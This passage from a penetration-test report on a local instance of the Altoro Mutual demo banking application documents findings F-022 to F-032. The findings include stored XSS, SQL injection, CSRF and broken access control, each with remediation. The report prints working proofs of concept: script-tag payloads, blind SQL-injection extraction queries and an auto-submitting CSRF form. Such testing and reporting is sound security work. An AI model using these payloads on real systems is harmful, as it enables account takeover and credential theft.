- Conduct a full authorization review of all other administrative functionality to identify any additional endpoints suffering from the same missing function-level access control.
- Treat this finding as a priority remediation item, as it fundamentally undermines the effectiveness of the role-based access control model and significantly amplifies the severity of the other findings in this report (SQL Injection, CSRF).

---

<a id="detail-doc-010"></a>

### <li>F-022 — Stored Cross-Site Scripting (XSS) via Account Type Parameter in Administrative Account Creation</li>

**Severity:** Critical (when chained with the confirmed Broken Access Control finding on the same endpoint)

**Affected Endpoint:** `POST /altoromutual/admin/addAccount` (injection point); rendered at `/altoromutual/bank/main.jsp` and the account summary "View Account Details" dropdown (execution point)

**Affected Parameter:** `accttypes`

**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)

**OWASP WSTG Reference:** WSTG-INPV-02 (Testing for Stored Cross Site Scripting)

#### Description

The `accttypes` parameter accepted by the administrative account-creation endpoint is stored verbatim into the `ACCOUNT_NAME` column of the `ACCOUNTS` table without any input validation, sanitization, or allowlist enforcement (as previously noted in the SQL Injection finding). This value is subsequently rendered, without output encoding, inside the "View Account Details" account-selection dropdown on the account summary page (`/altoromutual/bank/main.jsp`).

Because the stored value is injected directly into the page's HTML without HTML-entity encoding, an attacker can submit a value containing an executable `<script>` payload as the account type. The payload is persisted in the database and subsequently executes in the browser of **any user who views the account to which it was added** — not merely the user who submitted it — making this a persistent (stored) XSS vulnerability rather than a reflected one.

#### Evidence / Proof of Concept

**Request:**

```http
POST /altoromutual/admin/addAccount HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<SESSION_TOKEN>

username=admin&accttypes=IRA<script>alert(1)</script>
```

**Response:**

```http
HTTP/1.1 302
Location: admin.jsp
Content-Length: 0
```

The request completed successfully with no input validation rejecting the `<script>` payload, consistent with the previously documented absence of an allowlist on `accttypes`.

**Execution confirmed:** Upon subsequently loading `http://127.0.0.1:8082/altoromutual/bank/main.jsp` (the account summary page for the `admin` user), a JavaScript `alert(1)` dialog fired automatically, confirming that the injected payload was rendered and executed as live script in the context of the application's origin, rather than being displayed as inert text.

This confirms:
- The `ACCOUNT_NAME` value is rendered without HTML-entity encoding in the account-selection dropdown.
- The injected script executes in the security context (origin, session, cookies) of whichever user views that account — in this case, within the `admin` user's own authenticated session.

#### Impact

This finding is severe in isolation, and **critical when chained with the previously confirmed Broken Access Control finding** on this same endpoint:

- **Standalone impact:** Any user able to reach this endpoint can plant persistent JavaScript that executes in the browser of any other user who later views the affected account — enabling session token theft (via `document.cookie`, if the session cookie is not flagged `HttpOnly`), credential harvesting via injected fake login forms, or silent execution of authenticated actions on the victim's behalf.
- **Chained impact (critical):** Because the related Broken Access Control finding confirmed that a standard, non-administrative user (`sspeed`) can invoke this same endpoint to add an account — including an account on the `administrator`'s own user record — a low-privileged attacker can combine the two flaws to plant this XSS payload directly into the `administrator`'s account. The payload then executes automatically the next time the administrator performs a routine action (viewing their own account summary), with no social engineering, phishing, or suspicious link required. This effectively allows a low-privileged authenticated user to achieve script execution in the administrator's browser session, which — combined with the confirmed absence of CSRF protection and the confirmed absence of server-side authorization checks on other administrative actions — can be leveraged to perform arbitrary administrative actions (e.g., creating further accounts, modifying other users' data, or exfiltrating data via the confirmed SQL Injection finding) entirely within the administrator's authenticated context, without the administrator's knowledge.
- This represents a full privilege-escalation chain: **low-privileged user → stored XSS planted in admin's own account → script executes in admin's session → attacker-controlled actions performed with administrative privileges.**

#### Remediation

- Apply context-appropriate output encoding (HTML-entity encoding) to all user-controlled data before rendering it in HTML, including the `ACCOUNT_NAME` value wherever it is displayed (account dropdowns, account summaries, transaction history, or any other page referencing account names).
- Use a vetted, context-aware output-encoding library (e.g., OWASP Java Encoder) rather than ad hoc or manual escaping.
- Implement server-side input validation with an allowlist for the `accttypes` parameter (also recommended in the related SQL Injection finding), rejecting any value containing HTML/script metacharacters before it is ever persisted.
- Set the `HttpOnly` attribute on session cookies to reduce the impact of any residual XSS by preventing script-based access to `document.cookie`.
- Implement a restrictive Content-Security-Policy (CSP) header to limit the capability of any injected script (e.g., disallowing inline script execution) as a defense-in-depth measure.
- Remediate this finding in conjunction with the related Broken Access Control finding — fixing only one of the two still leaves a viable (if more limited) attack path through the other.

---


<a id="detail-doc-011"></a>

### <li>F-023 — Authenticated Session Remains Valid After Account Password Change</li>

**Severity:** Medium

**Affected Endpoint:** `POST /altoromutual/admin/changePassword`

**CWE:** CWE-613 (Insufficient Session Expiration)

**OWASP WSTG Reference:** WSTG-SESS-07 (Testing Session Timeout)

#### Description

The application does not invalidate existing authenticated sessions when an account's password is changed. Sessions established prior to the password change remain valid and active afterward, including sessions other than the one that performed the change.

Changing a password is a primary account-recovery action: when a user suspects their account has been compromised, they change the password to terminate any unauthorized access. If pre-existing sessions survive the password change, an attacker holding a previously issued session token retains full access even after the legitimate user has changed the credentials.

The application also does not require the current (old) password to be submitted in order to set a new one, which further lowers the barrier to abusing a stolen session.

#### Evidence / Proof of Concept

**Step 1 — Establish a session with the original password**

An authenticated session was created by logging in as `admin` with the original password. The issued session token was recorded (referred to below as `<OLD_SESSION_TOKEN>`).

**Step 2 — Change the password from a separate session**

Using a different authenticated session (`JSESSIONID=[REDACTED]`), the account password was changed:

```http
POST /altoromutual/admin/changePassword HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=[REDACTED]; AltoroAccounts=...

username=admin&password1=123456&password2=123456&change=Change+Password
```

**Observed Result:**

```http
HTTP/1.1 302
Location: admin.jsp
Content-Length: 0
```

The `302` redirect to `admin.jsp` and the application-level successful message ` Requested operation has completed successfully. ` confirm the password change completed successfully.

![alt text](./images/change_password_successfully.png)

**Step 3 — Confirm the pre-existing session is still valid**

After the password change, `<OLD_SESSION_TOKEN>` (issued in Step 1) remained valid and active. The session was able to continue accessing authenticated resources without being forced to re-authenticate with the new password.

> **Note:** To strengthen this finding, re-issue a privileged request (e.g. `POST /altoromutual/admin/addAccount` or `GET /altoromutual/admin/admin.jsp`) using `<OLD_SESSION_TOKEN>` *after* Step 2 and capture the `200 OK` response. This demonstrates the stale session retains privileged capability, not merely that the token is accepted.

#### Impact

An attacker who has obtained a valid session token can retain authenticated access even after the account owner changes the password. This defeats the primary remediation a user would take in response to a suspected compromise.

Potential consequences include:

- Persistence of unauthorized access after credential rotation.
- Reduced effectiveness of account-recovery and incident-response actions.
- Combined with the absence of old-password verification on the change operation, an attacker with a stolen session can change the password to lock out the legitimate user while retaining their own access.

#### Remediation

- On a successful password change, invalidate all server-side sessions associated with the account, with the possible exception of the session that initiated the change.
- Require the current (old) password to be submitted and verified before accepting a new password.
- Issue a fresh session identifier to the user after the password change, rather than reusing the prior session.
- Ensure session invalidation is enforced server-side (destroying the session state), not by relying on client-side cookie removal.

---

<a id="detail-doc-012"></a>

### <li>F-024 — Vertical Privilege Escalation — Low-Privileged User Can Change Administrator Password</li>

**Severity:** High

**Affected Endpoint:** `POST /altoromutual/admin/changePassword`

**CWE:** CWE-269 (Improper Privilege Management), CWE-862 (Missing Authorization)

**OWASP WSTG Reference:** WSTG-ATHZ-03 (Testing for Privilege Escalation)

#### Description

The administrative password-change function does not enforce authorization based on the caller's privilege level, and does not bind the target account to the authenticated session. Any authenticated user — regardless of role — can change the password of an arbitrary account, including the `admin` account, by submitting the target username in the request body.

The application's `AuthFilter` (mapped to `/bank/*` and the admin resources) only verifies that a valid authenticated user exists in the session. It does not verify that the user holds an administrative role, nor that the account named in `username` matches the authenticated user. As a result, the administrative function is exposed to all authenticated users.

This allows full takeover of the administrator account: a low-privileged user can set the admin password to a value of their choosing and then authenticate as `admin`.

#### Evidence / Proof of Concept

**Step 1 — Authenticate as a low-privileged user**

Logged in as `jsmith` (a non-administrative account) and obtained the session token `JSESSIONID=[REDACTED]`.

**Step 2 — Change the admin password using the low-privileged session**

```http
POST /altoromutual/admin/changePassword HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Referer: http://127.0.0.1:8082/altoromutual/admin/admin.jsp
Cookie: JSESSIONID=[REDACTED]; AltoroAccounts=

username=admin&password1=1234&password2=1234&change=Change+Password
```

**Observed Result:**

```http
HTTP/1.1 302
Location: admin.jsp
Content-Length: 0
```

The `302` redirect to `admin.jsp` indicates the password-change operation was accepted for the `admin` account, despite the request originating from a non-administrative session.

**Step 3 — Confirm account takeover**

Logged out and successfully authenticated as `admin` using the attacker-chosen password (`1234`), confirming full control of the administrator account.

> **Verification note:** This finding requires two supporting artifacts to be conclusive: (1) evidence that session `[REDACTED]` was authenticated as a non-administrative user (e.g. the login response for `jsmith`), and (2) the successful `admin` login with the new password from Step 3. Without both, the request alone does not distinguish a privilege-escalation from an administrator changing their own password.

#### Impact

Any registered, low-privileged user can take full control of the administrator account without any additional prerequisites (no stolen session, no social engineering). This grants access to all administrative functionality and represents a complete compromise of the application's access-control model.

Potential consequences include:

- Full takeover of the administrator account by any authenticated user.
- Unauthorized access to all administrative functions.
- Lockout of the legitimate administrator (the attacker controls the new password).
- A foundation for further compromise using elevated privileges.

#### Remediation

- Enforce role-based authorization server-side on all administrative endpoints; verify the caller holds an administrative role before processing the request.
- Bind the target account to the authenticated session: a non-administrative user must only be able to change their own password, and the `username` parameter should not be trusted to designate an arbitrary target.
- Require the current (old) password to be submitted and verified before accepting a new password.
- Apply authorization checks within the handler/servlet itself, not solely in a servlet filter that checks authentication only.

---

<a id="detail-doc-013"></a>

### <li>F-025 — SQL Injection in Password-Change Function (Error-Based Blind)</li>

**Severity:** Critical

**Affected Endpoint:** `POST /altoromutual/admin/changePassword` (parameters: `username`, `password1`)

**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)

**OWASP WSTG Reference:** WSTG-INPV-05 (Testing for SQL Injection)

#### Description

The password-change function builds its SQL statement by directly concatenating user-supplied input, with no parameterization or sanitization. Both the `username` and `password1` request parameters are injectable. An authenticated user can break out of the intended string context and inject arbitrary SQL into the `UPDATE` statement.

Because the handler returns the raw exception text to the caller, and because an `UPDATE` affecting zero rows is not an error (so the normal response does not differ between a matching and non-matching `WHERE`), standard content-based boolean and UNION techniques do not apply. Data extraction is instead achieved via an **error-based oracle**: a `CASE` expression that executes cleanly when a tested condition is true and raises a division-by-zero error when it is false. The reflected "success" versus "divide by zero" responses form a reliable one-bit oracle, allowing full blind extraction of database contents character by character.

#### Evidence / Proof of Concept

**Root Cause (white-box)**

```java
public static String changePassword(String username, String password) {
    try {
        Connection connection = getConnection();
        Statement statement = connection.createStatement();
        statement.execute(
            "UPDATE PEOPLE SET PASSWORD = '" + password +
            "' WHERE USER_ID = '" + username + "'");
        return null;
    } catch (SQLException e) {
        return e.toString();   // raw error reflected to the user
    }
}
```

**Step 1 — Confirm injection (error reflected)**

An unbalanced quote in `username` breaks SQL parsing and the raw error is returned to the page:

```
username=admin'  ...
-> Error: java.sql.SQLSyntaxErrorException: Lexical error ... Encountered: <EOF> ...
```

**Step 2 — Establish an error-based oracle**

A `CASE` expression is injected so that a true condition completes normally and a false condition triggers a runtime error:

```sql
... WHERE USER_ID='admin'
    AND (CASE WHEN (<condition>) THEN 1 ELSE 1/0 END)=1
    AND '1'='1'
```

- `<condition>` true  -> `Requested operation has completed successfully.`
- `<condition>` false -> `Error: ... divide by zero`

**Step 3 — Extract data character by character**

The oracle is combined with `SUBSTR` and `LENGTH` to read arbitrary values. Confirmed working request (tests the 2nd character of a stored password):

```http
POST /altoromutual/admin/changePassword HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<VALID_SESSION_TOKEN>

username=admin' AND (CASE WHEN SUBSTR((SELECT PASSWORD FROM PEOPLE WHERE USER_ID='admin'),2,1)='a' THEN 1 ELSE 1/0 END)=1 AND '1'='1&password1=bronx&password2=bronx&change=Change+Password
```

Iterating the `SUBSTR` position and binary-searching each character (and enumerating rows via `OFFSET n ROWS FETCH NEXT 1 ROWS ONLY`) allows extraction of any value in the database, including all `USER_ID` and `PASSWORD` rows in the `PEOPLE` table and the Derby system catalogs (`SYS.SYSTABLES`, `SYS.SYSCOLUMNS`).

#### Impact

An authenticated user can read and modify arbitrary data in the application database:

- **Confidentiality:** full extraction of all stored credentials and any other data, via the error-based oracle.
- **Integrity:** the injection resides in an `UPDATE` statement, so a crafted `WHERE` (e.g. an always-true condition) can overwrite data across the table, including resetting every user's password.
- Combined with the reflected error messages, exploitation requires no blind guesswork about the backend.

#### Remediation

- Use parameterized queries (`PreparedStatement` with bind variables) for all SQL; never concatenate user input into statements.
- Apply server-side input validation (type, length, allowed characters) as defense in depth.
- Return generic error messages to the client; log detailed exceptions server-side only (this also resolves the related verbose-error finding).
- Enforce least-privilege on the application's database account.

---

<a id="detail-doc-014"></a>

### <li>F-026 — Cross-Site Request Forgery on Password-Change Function</li>

**Severity:** High

**Affected Endpoint:** `POST /altoromutual/admin/changePassword`

**CWE:** CWE-352 (Cross-Site Request Forgery)

**OWASP WSTG Reference:** WSTG-SESS-05 (Testing for Cross Site Request Forgery)

#### Description

The password-change function performs a state-changing operation while relying solely on the ambient session cookie for authorization. The request carries no anti-CSRF token, the server does not validate the `Origin`/`Referer` header, no custom header is required, and the current password is not required. A cross-origin page can therefore force an authenticated victim's browser to change a password without the victim's knowledge.

Because the target account is specified by the client-supplied `username` parameter (which is not bound to the session and not authorization-checked), the attack can target the administrator account directly, resulting in account takeover.

#### Evidence / Proof of Concept

**1. No anti-CSRF token**

The request body contains no token; authorization depends only on the session cookie:

```
username=admin&password1=bronx&password2=bronx&change=Change+Password
```

**2. Origin/Referer not validated**

Replaying the request with a forged, attacker-controlled `Referer` still succeeded:

```
Referer: http://example.com
-> HTTP/1.1 302  Location: admin.jsp   (password changed)
```

**3. Cross-origin exploitation confirmed**

The following PoC was loaded from a different origin (a local `file://` HTML document) in a browser with an authenticated Altoro session. The form auto-submitted and the admin password was changed to the attacker-chosen value, confirming the session cookie is attached on cross-site requests (SameSite does not prevent the attack):

```html
<html>
  <body>
    <form action="http://127.0.0.1:8082/altoromutual/admin/changePassword" method="POST">
      <input type="hidden" name="username" value="admin" />
      <input type="hidden" name="password1" value="bronx1" />
      <input type="hidden" name="password2" value="bronx1" />
      <input type="hidden" name="change" value="Change Password" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

Logging in afterwards as `admin` with the attacker-set password confirmed the change.

#### Impact

An attacker can take over an arbitrary account, including the administrator, by luring an authenticated victim to a malicious page. No interaction beyond visiting the page is required. Because `username` is attacker-controlled and the current password is not verified, the admin account can be targeted directly, and the legitimate owner is locked out.

#### Remediation

- Implement a per-session, unpredictable anti-CSRF token on all state-changing requests and validate it server-side.
- Validate the `Origin`/`Referer` header as defense in depth.
- Require the user's current password to authorize a password change.
- Set session cookies with `SameSite=Strict` (or `Lax`) and `Secure`.
- Bind the operation to the authenticated session rather than a client-supplied `username`.

---

<a id="detail-doc-015"></a>

### <li>F-027 — Password Change Does Not Require the Current Password</li>

**Severity:** Medium

**Affected Endpoint:** `POST /altoromutual/admin/changePassword`

**CWE:** CWE-620 (Unverified Password Change)

**OWASP WSTG Reference:** WSTG-ATHN-09 (Testing for Weak Password Change or Reset Functionalities)

#### Description

The password-change function sets a new password using only `username`, `password1`, and `password2`. It does not require or verify the account's current password. This removes a key safeguard and acts as a force-multiplier for other issues on the same endpoint: combined with the absence of a CSRF token (CWE-352) and the lack of authorization on the `username` parameter (CWE-862), an attacker can change an arbitrary account's password without ever knowing the existing one.

#### Evidence / Proof of Concept

A successful change requires no current-password field:

```
username=admin&password1=bronx&password2=bronx&change=Change+Password
-> HTTP/1.1 302  Location: admin.jsp   (password changed)
```

No `oldPassword`/`currentPassword` parameter is present or validated.

#### Impact

Any actor able to issue the request — via CSRF, a hijacked session, or the broken authorization on `username` — can take over an account without possessing its current credentials. See also the CSRF (CWE-352) and missing-authorization (CWE-862) findings on this endpoint.

#### Remediation

- Require the user's current password and verify it server-side before applying any change.
- Re-authenticate for sensitive actions and combine with an anti-CSRF token.

---

<a id="detail-doc-016"></a>

### <li>F-028 — Weak Password Policy</li>

**Severity:** Low

**Affected Endpoint:** `POST /altoromutual/admin/changePassword`

**CWE:** CWE-521 (Weak Password Requirements)

**OWASP WSTG Reference:** WSTG-ATHN-07 (Testing for Weak Password Policy)

#### Description

The application accepts trivially weak passwords. Values such as `1234` and `bronx` were accepted with no minimum length, complexity, or common-password checks enforced.

#### Evidence / Proof of Concept

```
username=admin&password1=1234&password2=1234&change=Change+Password
-> HTTP/1.1 302  Location: admin.jsp   (accepted)
```

Short, all-lowercase, and dictionary values are accepted without rejection.

#### Impact

Weak passwords are easily guessed or brute-forced, increasing the risk of account compromise, especially given the absence of account lockout.

#### Remediation

- Enforce a minimum length (e.g. 12+ characters) and complexity, and screen against breached/common-password lists.
- Add account lockout / rate limiting on authentication.

---

<a id="detail-doc-017"></a>

### <li>F-029 — Stored Cross-Site Scripting in User Management (addUser)</li>

**Severity:** High

**Affected Endpoint:** `POST /altoromutual/admin/addUser` (parameter: `username`); rendered on `/altoromutual/admin/admin.jsp`

**CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation)

**OWASP WSTG Reference:** WSTG-INPV-02 (Testing for Stored Cross Site Scripting)

#### Description

The user-creation function stores the `username` value without sanitization and the administrative page (`admin.jsp`) later renders it into the HTML of a user dropdown without output encoding. A script supplied as a username is persisted to the database and executes in the browser of any user who subsequently loads `admin.jsp` — including administrators.

#### Evidence / Proof of Concept

**Step 1 — Store the payload via `addUser`**

```http
POST /altoromutual/admin/addUser HTTP/1.1
Host: 127.0.0.1:8082
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<VALID_SESSION_TOKEN>

firstname=Thomas&lastname=Cruise&username=tompibdq<script>alert("shan")</script>koy9f&password1=33baobao&password2=33baobao&add=Add+User
```

Response: `HTTP/1.1 302  Location: admin.jsp`.

**Step 2 — Payload reflected unencoded from storage**

A subsequent, payload-free request `GET /altoromutual/admin/admin.jsp` returns the stored value rendered without encoding inside a `<select>` option:

```html
<option value="tompibdq<script>alert("shan")</script>koy9f">...
```

**Step 3 — Execution confirmed**

Loading `admin.jsp` (clean URL, no payload in the request) executed the injected script: the `alert("shan")` dialog fired in the browser. Because the triggering request contains no payload, the script originates from storage — confirming this is stored (persistent) XSS, not reflected.

#### Impact

Arbitrary JavaScript executes in the context of any user viewing the admin user list, in the victim's authenticated session. An attacker can steal session cookies (if not `HttpOnly`), perform actions as the victim, or pivot further. Combined with the lack of role-based authorization on the admin endpoints, a low-privileged user can plant a payload that executes in an administrator's browser, achieving privilege escalation.

#### Remediation

- Apply context-appropriate output encoding when rendering user-supplied data into HTML (HTML-entity-encode `< > " ' &`); prefer a framework auto-escaping mechanism / JSTL `<c:out>`.
- Validate and constrain input (e.g. an allow-list character set for usernames) as defense in depth.
- Set `HttpOnly` (and `Secure`, `SameSite`) on session cookies to limit cookie theft via XSS.
- Deploy a Content-Security-Policy to reduce the impact of injected scripts.
- Enforce role-based authorization on all administrative endpoints so low-privileged users cannot reach `addUser`.

---

<a id="detail-doc-018"></a>

### <li>F-030 — SQL Injection in User Creation (addUser, Error-Based Blind)</li>

**Severity:** Critical

**Affected Endpoint:** `POST /altoromutual/admin/addUser` (parameter: `username`)

**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)

**OWASP WSTG Reference:** WSTG-INPV-05 (Testing for SQL Injection)

#### Description

The user-creation function builds its `INSERT` statement by directly concatenating the `username` parameter into the SQL string, with no parameterization or sanitization. An authenticated user can break out of the intended string context and inject arbitrary SQL into the statement.

The backend is Apache Derby, which does not support stacked queries and has no sleep function, and the injection sits in an `INSERT` statement where UNION and standard content-based boolean techniques do not apply. However, the handler returns raw exception text to the page, enabling **error-based blind** extraction: a `CASE` expression is crafted so that a tested condition executes cleanly when true and raises a division-by-zero error when false. The resulting "success" versus "error" responses form a reliable oracle for extracting arbitrary database contents character by character. (This is the same concatenation weakness also present in `changePassword`; see that finding.)

#### Evidence / Proof of Concept

**Establish the oracle (true -> success, false -> divide by zero)**

The division is wrapped in a string function (`SUBSTR`) so the `ELSE` branch is VARCHAR-typed and satisfies Derby's string-concatenation context, while still raising a runtime error when evaluated:

```
username=thomp1'||(CASE WHEN (1=2) THEN '' ELSE SUBSTR('x',1/0,1) END)||'
  -> Error: java.sql.SQLDataException: Attempt to divide by zero.

username=thomp1'||(CASE WHEN (1=1) THEN '' ELSE SUBSTR('x',1/0,1) END)||'
  -> Requested operation has completed successfully.
```

**Extract data (admin password recovered)**

```
firstname=Shan&lastname=Shan&username=thomp1'||(CASE WHEN SUBSTR((SELECT PASSWORD FROM PEOPLE WHERE USER_ID='admin'),2,1)='d' THEN '' ELSE SUBSTR('x',1/0,1) END)||'&password1=33baobao&password2=33baobao&add=Add+User
  -> Requested operation has completed successfully.   (2nd char of admin's password = 'd')
```

Iterating the `SUBSTR` position and binary-searching each character recovers the full stored password of any account; the Derby system catalogs (`SYS.SYSTABLES`, `SYS.SYSCOLUMNS`) allow full schema enumeration.

**Note on exploitation mechanics:** because `USER_ID` is a primary key, each successful (true) probe inserts a row named after the prefix, so a fixed prefix causes a primary-key collision on the next true result. A unique prefix per request (e.g. via a Burp Intruder Pitchfork counter) avoids this.

#### Impact

An authenticated user can read and modify arbitrary data in the application database:

- **Confidentiality:** full extraction of all stored data, including every account's plaintext credentials.
- **Integrity:** the injection resides in an `INSERT` statement, allowing manipulation of inserted data; the injectable `username` may also permit control over other inserted column values (e.g. the account `ROLE`), warranting review for privilege-escalation potential.
- Reflected database errors make exploitation reliable.

#### Remediation

- Use parameterized queries (`PreparedStatement` with bind variables) for all database access; never concatenate user input into SQL.
- Apply server-side input validation (type, length, allowed characters) as defense in depth.
- Return generic error messages to the client and log detailed exceptions server-side only.
- Enforce least privilege on the application's database account.

---

<a id="detail-doc-019"></a>

### <li>F-031 — Broken Access Control in User Creation Function</li>

**Severity:** Critical (Confirmed)

**Affected Endpoint:** `POST /altoromutual/admin/addUser`

**Affected Parameters:** `firstname`, `lastname`, `username`, `password1`, `password2`

**CWE:** CWE-862 (Missing Authorization) / CWE-285 (Improper Authorization) / CWE-16 (Configuration)

**OWASP WSTG Reference:** WSTG-ATHZ-02 (Testing for Bypassing Authorization Schema), WSTG-ATHZ-03 (Testing for Privilege Escalation)

**OWASP Top 10:** A01:2021 — Broken Access Control

**Prerequisite:** A valid, authenticated session belonging to any user account, regardless of assigned role.

**Status:** Broken Access Control confirmed through dynamic testing, deployment-descriptor (`web.xml`) review, and source code review of the persistence logic (`DBUtil.addUser()`).

#### Description

The administrative user-provisioning endpoint `/altoromutual/admin/addUser` performs no effective server-side authorization check to verify that the requesting session belongs to a user with administrative privileges.

The "ADMINISTRATION → Edit Users → Add New User" functionality is only exposed in the application's navigation UI to users logged in with an administrative role. However, this restriction exists only at the presentation layer. Dynamic testing confirmed that the underlying endpoint accepts and fully processes requests from any authenticated session, regardless of the account's assigned role, allowing a standard, non-administrative user to provision entirely new user accounts.

Root cause analysis of `web.xml` confirmed that this is the result of a filter configuration defect rather than a complete absence of access control logic — the application appears to have been designed with a dedicated role-enforcement filter, but that filter is never actually invoked due to a URL-pattern typo (see Source Code Analysis).

This finding shares the same systemic root cause as the previously documented Broken Access Control finding affecting `POST /altoromutual/admin/addAccount` — both endpoints are mapped to the same `AdminServlet` and are covered by the same misconfigured filter chain — but constitutes an independent finding because its impact (unauthorized account creation) is materially different from, and arguably more severe than, unauthorized modification of an existing account's data.

#### Source Code Analysis

**1. Misconfigured Filter Mapping — `web.xml`**

Review of the application's deployment descriptor (`web.xml`) identified the root cause of the missing authorization enforcement on all `/admin/*` endpoints, including `addUser`.

Two filters are defined:

```xml
<filter>
  <filter-name>AuthFilter</filter-name>
  <filter-class>com.ibm.security.appscan.altoromutual.filter.AuthFilter</filter-class>
</filter>
<filter>
  <filter-name>AdminFilter</filter-name>
  <filter-class>com.ibm.security.appscan.altoromutual.filter.AdminFilter</filter-class>
</filter>
```

Their URL-pattern mappings, however, are defined as follows:

```xml
<filter-mapping>
  <filter-name>AuthFilter</filter-name>
  <url-pattern>/admin/*</url-pattern>
  ...
</filter-mapping>
<filter-mapping>
  <filter-name>AdminFilter</filter-name>
  <url-pattern>/adimn/*</url-pattern>
  ...
</filter-mapping>
```

The `AdminFilter` — the filter whose name indicates it is responsible for enforcing administrator-only access — is mapped to the URL pattern `/adimn/*`, a misspelling of `/admin/*`. Because servlet container filter mappings are matched by exact literal string comparison, `/adimn/*` never matches any real request path in the application (all administrative endpoints, including `addUser`, are correctly routed under `/admin/*`). Consequently, `AdminFilter` is never invoked for any request, regardless of the requesting user's role.

The only filter actually applied to `/admin/*` (and therefore to `addUser`) is `AuthFilter`, which is also applied identically to `/bank/*` and `/account.jsp`. This shared scope strongly indicates that `AuthFilter` enforces only **authentication** (i.e., "is there a valid session?"), not **authorization** (i.e., "does this session have the `admin` role?") — consistent with the observed behavior that unauthenticated requests are rejected, while any authenticated session, regardless of role, is accepted.

This single-character typo (`adimn` vs. `admin`) is sufficient to fully disable the application's intended role-based access control for the entire administrative module, and independently explains the Broken Access Control findings observed on both `addUser` and `addAccount`.


#### Evidence / Proof of Concept

Testing was performed using a valid, authenticated session belonging to a standard, non-administrative user account.

**HTTP Request**

```http
POST /altoromutual/admin/addUser HTTP/1.1
Host: 127.0.0.1:8082
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:162.0) Gecko/20100101 Firefox/162.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Origin: http://127.0.0.1:8082
Connection: keep-alive
Referer: http://127.0.0.1:8082/altoromutual/admin/admin.jsp
Cookie: JSESSIONID=<NON_ADMIN_SESSION_TOKEN>; AltoroAccounts=<...>
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
Content-Length: 83

firstname=A1&lastname=B1&username=tomcat31&password1=123&password2=123&add=Add+User
```

**Result**

The request succeeded. A new user account (`tomcat31`) was created in the application with a `ROLE` of `user` (per confirmed server-side logic), with no access-denied response, redirect-to-login, or any other indication that the request was rejected based on the requesting session's role — consistent with the confirmed absence of effective `AdminFilter` enforcement identified in the Source Code Analysis above.

**The Broken Access Control vulnerability was confirmed through dynamic request replay using a non-administrative session, with the root cause independently confirmed through review of the application's `web.xml` filter configuration and `DBUtil.addUser()` source code.**

#### Impact

- Any authenticated user, regardless of assigned role, can create new, fully functional user accounts within the application, bypassing any intended administrative approval or governance process for user provisioning.
- This enables an attacker who has compromised or obtained access to **any** low-privileged account to establish a **persistent backdoor account** of their own choosing. This backdoor remains valid and usable even if the originally compromised credentials are later discovered, rotated, or revoked, providing durable unauthorized access independent of the initial point of compromise.
- Unauthorized account creation undermines auditability and incident response: illegitimately created accounts may not be distinguishable from legitimate ones without reviewing account-creation records, complicating detection and remediation following a compromise.
- Combined with the related CSRF finding on this application, an attacker could potentially forge a cross-site request to silently create a backdoor account on behalf of any logged-in user who visits an attacker-controlled page, without that user's knowledge (not independently verified for this specific endpoint).


#### Remediation

**Required Fix**

- Correct the URL-pattern typo in `web.xml`, changing `/adimn/*` to `/admin/*` in the `AdminFilter` mapping, so that the intended role-based authorization check is actually invoked for all administrative endpoints.
- After correcting the mapping, verify that `AdminFilter`'s internal logic correctly enforces an `admin`-role check (rather than merely duplicating `AuthFilter`'s authentication-only check) before considering this finding fully remediated.
- Apply this fix consistently to `addUser`, `addAccount`, `changePassword`, and any other function routed through `AdminServlet` under `/admin/*`.

**Recommended Security Improvements**

- Add a configuration-level regression test (or a deployment-time validation check) that confirms every `filter-mapping` URL pattern in `web.xml` is syntactically valid and actually matches at least one real `servlet-mapping` in the same file, to catch this class of typo-driven misconfiguration before deployment.
- Return an explicit `403 Forbidden` response for unauthorized access attempts, and log such attempts for security monitoring and incident detection.
- Implement an audit trail for account creation (who created each account, when, and from which session) to support detection of unauthorized provisioning even where the underlying authorization flaw has not yet been remediated.

**Regression Testing**

- Add automated authorization regression tests confirming that `addUser`, `addAccount`, `changePassword`, and other `/admin/*` endpoints reject requests from sessions without the `admin` role.
- Verify that newly created accounts are always assigned the intended default role, regardless of request parameters supplied.
- Verify that UI-level hiding of administrative menu items is not relied upon as the sole access control mechanism during future development.
- Add a build/deployment-time check that fails the build if any `filter-mapping` URL pattern does not correspond to an actual, reachable application path.

---

<a id="detail-doc-020"></a>

### <li>F-032 — Cross-Site Request Forgery (CSRF) in User Creation Function</li>

**Severity:** Critical

**Affected Endpoint:** `POST /altoromutual/admin/addUser`

**Affected Parameters:** `firstname`, `lastname`, `username`, `password1`, `password2`

**CWE:** CWE-352 (Cross-Site Request Forgery)

**OWASP WSTG Reference:** WSTG-SESS-05 (Testing for Cross Site Request Forgery)

**OWASP Top 10:** A01:2021 — Broken Access Control

**Status:** Confirmed through dynamic testing using a Burp Suite Professional-generated CSRF proof-of-concept.

#### Description

The user-provisioning endpoint `/altoromutual/admin/addUser` is vulnerable to Cross-Site Request Forgery. As with the related finding on `/altoromutual/admin/addAccount`, the form submits a standard `POST` request authenticated solely via the `JSESSIONID` session cookie, with no anti-CSRF token, no `SameSite` cookie attribute, and no `Origin`/`Referer` validation.

This finding compounds the severity of the previously confirmed Broken Access Control vulnerability on this same endpoint (root-caused to a `web.xml` filter-mapping typo that disables the intended `AdminFilter` role check). Because that flaw means `addUser` processes requests from **any** authenticated session regardless of role, this CSRF vulnerability is not limited to forging requests from an administrator's session — a forged request succeeds identically whether the unwitting victim is an administrator or any standard, logged-in user. Every authenticated user of the application is therefore a viable target for this attack.

#### Evidence / Proof of Concept

